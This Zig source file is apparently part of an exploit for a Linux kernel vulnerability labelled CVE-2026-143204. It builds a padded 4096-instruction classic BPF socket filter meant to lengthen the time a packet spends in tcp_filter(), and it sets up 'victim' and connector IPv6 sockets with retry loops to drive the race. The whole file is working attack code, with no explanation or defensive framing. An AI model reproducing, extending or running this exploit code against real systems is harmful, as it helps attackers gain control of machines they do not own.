//! Socket plumbing for the CVE-2026-143204 chain: the 4082-instruction
//! cBPF "hot" filter, IPv6 listener / connector builders, and the
//! connect/accept retry loops.  Fallible operations return `SysError!T`.

const std = @import("std");
const s = @import("xr_sys.zig");
const sys = @import("sys.zig");
const errno = @import("errno.zig");

// ---- BPF encoding --------------------------------------------------------

const BPF_LD: u16 = 0x00;
const BPF_LDX: u16 = 0x01;
const BPF_ALU: u16 = 0x04;
const BPF_JMP: u16 = 0x05;
const BPF_RET: u16 = 0x06;
const BPF_MISC: u16 = 0x07;

const BPF_W: u16 = 0x00;
const BPF_B: u16 = 0x10;

const BPF_IMM: u16 = 0x00;
const BPF_ABS: u16 = 0x20;
const BPF_IND: u16 = 0x40;
const BPF_LEN: u16 = 0x80;

const BPF_RSH: u16 = 0x70;
const BPF_LSH: u16 = 0x60;
const BPF_DIV: u16 = 0x30;
const BPF_MOD: u16 = 0x90;

const BPF_JA: u16 = 0x00;
const BPF_JEQ: u16 = 0x10;
const BPF_JGT: u16 = 0x20;

const BPF_K: u16 = 0x00;
const BPF_X: u16 = 0x08;
const BPF_A: u16 = 0x10;
const BPF_TAX: u16 = 0x00;

pub const BPF_MAXINSNS: usize = 4096;
const CBPF_HOT_INSNS: usize = 4082;
const PAY_OFFSETS: usize = 3900;
/// SKF_AD_OFF (-0x1000) + SKF_AD_PAY_OFFSET (52)
const SKF_AD_PAY_OFFSET: u32 = @bitCast(@as(i32, -4096 + 52));

pub const SockFilter = extern struct {
    code: u16,
    jt: u8,
    jf: u8,
    k: u32,

    fn init(code: u16, jt: u8, jf: u8, k: u32) SockFilter {
        return .{ .code = code, .jt = jt, .jf = jf, .k = k };
    }
};

const SockFprog = extern struct {
    len: u16,
    pad: [6]u8 = @splat(0),
    filter: [*]const SockFilter,
};

var g_filter: [BPF_MAXINSNS]SockFilter = undefined;

/// Build the 4082-instruction filter exactly like the reference: the hot
/// path does 3900 pay-offset loads plus `x_divs` divisions, stretching the
/// time the packet sits inside `tcp_filter()`.
pub fn buildHotFilter(x_divs: u32) error{InvalidFilter}![]const SockFilter {
    var index: usize = 0;
    g_filter[index] = SockFilter.init(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_MISC | BPF_TAX, 0, 0, 0);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_RET | BPF_K, 0, 0, 0xffffffff);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, 'P');
    index += 1;
    const jump_over_hot = index;
    index += 1;

    var remaining: usize = CBPF_HOT_INSNS - 1;
    for (0..PAY_OFFSETS) |_| {
        g_filter[index] = SockFilter.init(BPF_LD | BPF_W | BPF_ABS, 0, 0, SKF_AD_PAY_OFFSET);
        index += 1;
    }
    remaining -= PAY_OFFSETS;
    g_filter[index] = SockFilter.init(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    index += 1;
    remaining -= 1;
    if (x_divs != 0) {
        g_filter[index] = SockFilter.init(BPF_LDX | BPF_IMM, 0, 0, 1);
        index += 1;
        remaining -= 1;
        for (0..x_divs) |_| {
            g_filter[index] = SockFilter.init(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
            index += 1;
        }
        remaining -= x_divs;
    }
    for (0..remaining) |_| {
        g_filter[index] = SockFilter.init(BPF_ALU | BPF_MOD | BPF_K, 0, 0, 0xffffffff);
        index += 1;
    }
    g_filter[index] = SockFilter.init(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_RET | BPF_A, 0, 0, 0);
    index += 1;

    const classifier = index;
    if (classifier <= jump_over_hot + 1) return error.InvalidFilter;
    g_filter[jump_over_hot] = SockFilter.init(BPF_JMP | BPF_JA, 0, 0, @intCast(classifier - jump_over_hot - 1));
    g_filter[index] = SockFilter.init(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, 'L');
    index += 1;
    g_filter[index] = SockFilter.init(BPF_RET | BPF_K, 0, 0, 0);
    index += 1;
    g_filter[index] = SockFilter.init(BPF_RET | BPF_K, 0, 0, 0xffffffff);
    index += 1;
    if (index != BPF_MAXINSNS) return error.InvalidFilter;
    return g_filter[0..BPF_MAXINSNS];
}

pub fn attachHotFilter(fd: i32, filter: []const SockFilter) s.SysError!void {
    const prog = SockFprog{ .len = @intCast(filter.len), .filter = filter.ptr };
    try s.setsockopt(fd, s.SOL_SOCKET, s.SO_ATTACH_FILTER, &prog, @sizeOf(SockFprog));
}

// ---- address helpers -----------------------------------------------------

pub fn anyAddr6() [16]u8 {
    return @splat(0);
}
pub fn loopbackAddr6() [16]u8 {
    return .{ 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1 };
}

pub fn htons(v: u16) u16 {
    return @byteSwap(v);
}

// ---- option helpers ------------------------------------------------------

pub fn setIntOpt(fd: i32, level: u32, opt: u32, value: u32) s.SysError!void {
    var v: u32 = value;
    try s.setsockopt(fd, level, opt, &v, 4);
}

pub fn connectUntil(fd: i32, addr: *const anyopaque, len: u32, deadline_ms: i64) s.SysError!void {
    var attempts: u32 = 0;
    while (true) {
        if (s.connect(fd, addr, len)) {
            return;
        } else |err| switch (err) {
            error.AlreadyConnected => return,
            error.InProgress, error.AlreadyInProgress, error.Interrupted => {},
            else => return err,
        }
        if (sys.nowMs() >= deadline_ms) return error.TimedOut;
        attempts += 1;
        if (attempts >= 128) break;
    }
    while (true) {
        const now = sys.nowMs();
        if (now >= deadline_ms) return error.TimedOut;
        var timeout: i32 = @intCast(@divTrunc(deadline_ms - now + 999, 1000));
        if (timeout < 1) timeout = 1;
        const ready = s.pollFd(fd, s.POLLOUT, timeout) catch |err| switch (err) {
            error.Interrupted => continue,
            else => return err,
        };
        if (!ready) return error.TimedOut;
        var err_code: i32 = 0;
        var elen: u32 = 4;
        try s.getsockopt(fd, s.SOL_SOCKET, s.SO_ERROR, &err_code, &elen);
        if (err_code != 0) return errno.fromErrno(err_code);
        return;
    }
}

pub fn acceptUntil(listener: i32, deadline_ms: i64) s.SysError!i32 {
    var attempts: u32 = 0;
    while (true) {
        if (s.accept4(listener, s.SOCK_NONBLOCK | s.SOCK_CLOEXEC)) |fd| {
            return fd;
        } else |err| switch (err) {
            error.WouldBlock, error.Interrupted => {},
            else => return err,
        }
        if (sys.nowMs() >= deadline_ms) return error.TimedOut;
        attempts += 1;
        if (attempts >= 128) break;
    }
    while (true) {
        const now = sys.nowMs();
        if (now >= deadline_ms) return error.TimedOut;
        var timeout: i32 = @intCast(@divTrunc(deadline_ms - now + 999, 1000));
        if (timeout < 1) timeout = 1;
        const ready = s.pollFd(listener, s.POLLIN, timeout) catch |err| switch (err) {
            error.Interrupted => continue,
            else => return err,
        };
        if (!ready) return error.TimedOut;
        if (s.accept4(listener, s.SOCK_NONBLOCK | s.SOCK_CLOEXEC)) |fd| {
            return fd;
        } else |err| switch (err) {
            error.WouldBlock, error.Interrupted => continue,
            else => return err,
        }
    }
}

pub fn sendOnce(fd: i32, data: []const u8) s.SysError!void {
    while (true) {
        const n = s.sendto(fd, data, s.MSG_DONTWAIT | s.MSG_NOSIGNAL) catch |err| switch (err) {
            error.Interrupted => continue,
            else => return err,
        };
        if (n == data.len) return;
        return error.InputOutput;
    }
}

// ---- builders ------------------------------------------------------------

pub const Endpoint = struct { fd: i32, addr: s.SockaddrIn6 };

/// AF_INET6 TCP listener with the hot filter attached (the "victim").
pub fn makeVictim(port: u16, filter: []const SockFilter) s.SysError!Endpoint {
    const fd = try s.socket(s.AF_INET6, s.SOCK_STREAM | s.SOCK_NONBLOCK | s.SOCK_CLOEXEC, 0);
    errdefer sys.close(fd);
    var one: u32 = 1;
    var zero: u32 = 0;
    var timeout: u32 = 65000;
    try s.setsockopt(fd, s.SOL_SOCKET, s.SO_REUSEADDR, &one, 4);
    try s.setsockopt(fd, s.IPPROTO_IPV6, s.IPV6_V6ONLY, &zero, 4);
    try s.setsockopt(fd, s.IPPROTO_TCP, s.TCP_NODELAY, &one, 4);
    try s.setsockopt(fd, s.IPPROTO_TCP, s.TCP_DEFER_ACCEPT, &one, 4);
    try s.setsockopt(fd, s.IPPROTO_TCP, s.TCP_USER_TIMEOUT, &timeout, 4);

    var addr = s.SockaddrIn6{
        .family = s.AF_INET6,
        .port = htons(port),
        .addr = anyAddr6(),
    };
    try s.bind(fd, &addr, @sizeOf(s.SockaddrIn6));
    try s.listen(fd, 16);
    try attachHotFilter(fd, filter);
    var bound: s.SockaddrIn6 = undefined;
    var alen: u32 = @sizeOf(s.SockaddrIn6);
    try s.getsockname(fd, &bound, &alen);
    bound.addr = loopbackAddr6();
    return .{ .fd = fd, .addr = bound };
}

/// Loopback connector ("Q") that binds a fixed port without listening.
pub fn makeQ(port: u16) s.SysError!Endpoint {
    const fd = try s.socket(s.AF_INET6, s.SOCK_STREAM | s.SOCK_NONBLOCK | s.SOCK_CLOEXEC, 0);
    errdefer sys.close(fd);
    var one: u32 = 1;
    var timeout: u32 = 65000;
    try s.setsockopt(fd, s.SOL_SOCKET, s.SO_REUSEADDR, &one, 4);
    try s.setsockopt(fd, s.IPPROTO_TCP, s.TCP_NODELAY, &one, 4);
    try s.setsockopt(fd, s.IPPROTO_TCP, s.TCP_USER_TIMEOUT, &timeout, 4);
    var addr = s.SockaddrIn6{
        .family = s.AF_INET6,
        .port = htons(port),
        .addr = loopbackAddr6(),
    };
    try s.bind(fd, &addr, @sizeOf(s.SockaddrIn6));
    var bound: s.SockaddrIn6 = undefined;
    var alen: u32 = @sizeOf(s.SockaddrIn6);
    try s.getsockname(fd, &bound, &alen);
    return .{ .fd = fd, .addr = bound };
}
